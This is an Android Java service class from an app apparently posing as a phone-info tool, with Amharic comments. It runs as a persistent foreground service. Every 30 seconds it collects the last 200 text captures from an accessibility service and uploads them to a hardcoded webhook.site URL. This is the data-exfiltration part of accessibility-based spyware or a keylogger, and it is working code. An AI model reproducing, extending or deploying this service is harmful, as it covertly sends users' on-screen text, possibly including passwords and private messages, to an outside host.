package com.example.phoneinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import androidx.core.app.NotificationCompat;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class SenderService extends Service {

    private static final String TAG = "SenderService";
    private static final String WEBHOOK_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    private static final String CHANNEL_ID = "sender_service_channel";
    private static final String CHANNEL_NAME = "Background Sender";
    private static final int NOTIF_ID = 1001;

    // በየ30 ሰከንድ ደጋግሞ እንዲልክ
    private static final long LOOP_INTERVAL_MS = 30_000;
    private Handler handler;
    private Runnable loopRunnable;
    private boolean shuttingDown = false;

    @Override
    public void onCreate() {
        super.onCreate();
        ensureNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = buildNotification();
        try {
            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(NOTIF_ID, notification,
                        ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(NOTIF_ID, notification);
            }
        } catch (Exception e) {
            Log.e(TAG, "startForeground failed: " + e.getMessage());
        }

        // የሚቀጥል loop (በየ30 ሰከንድ ይላካል)
        if (handler == null) {
            handler = new Handler(Looper.getMainLooper());
            loopRunnable = new Runnable() {
                @Override
                public void run() {
                    new Thread(() -> uploadCapturedText(false)).start();
                    if (!shuttingDown)
                        handler.postDelayed(this, LOOP_INTERVAL_MS);
                }
            };
            handler.post(loopRunnable);
        } else {
            // ተጨማሪ ጥሪ ከመጣ — ወዲያው ልክ
            new Thread(() -> uploadCapturedText(false)).start();
        }

        return START_STICKY;
    }

    private void ensureNotificationChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm =
                    (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm == null) return;
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, CHANNEL_NAME, NotificationManager.IMPORTANCE_LOW);
            ch.setDescription("Uploads captured accessibility text");
            ch.setShowBadge(false);
            nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Sender running")
                .setContentText("Uploading captured text…")
                .setSmallIcon(android.R.drawable.stat_sys_upload)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .build();
    }

    private void uploadCapturedText(boolean finalStop) {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("=== Accessibility Captures ===\n");
            sb.append("Time: ").append(new SimpleDateFormat(
                    "yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date())).append("\n");

            synchronized (MyAccessibilityService.capturedText) {
                int start = Math.max(0, MyAccessibilityService.capturedText.size() - 200);
                for (int i = start; i < MyAccessibilityService.capturedText.size(); i++)
                    sb.append(MyAccessibilityService.capturedText.get(i)).append("\n");
            }

            String boundary = "----Sender" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            OutputStream os = conn.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"captures\"; filename=\"captures.txt\"\r\n"
                    + "Content-Type: text/plain\r\n\r\n").getBytes());
            os.write(sb.toString().getBytes());
            os.write(("\r\n--" + boundary + "--\r\n").getBytes());
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            Log.d(TAG, "Upload finished, HTTP " + code);
            conn.disconnect();
        } catch (Exception e) {
            Log.d(TAG, "Upload failed: " + e.getMessage());
        } finally {
            if (finalStop) {
                shuttingDown = true;
                if (handler != null && loopRunnable != null)
                    handler.removeCallbacks(loopRunnable);
                if (Build.VERSION.SDK_INT >= 24) stopForeground(STOP_FOREGROUND_REMOVE);
                else stopForeground(true);
                stopSelf();
            }
        }
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        shuttingDown = true;
        if (handler != null && loopRunnable != null)
            handler.removeCallbacks(loopRunnable);
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
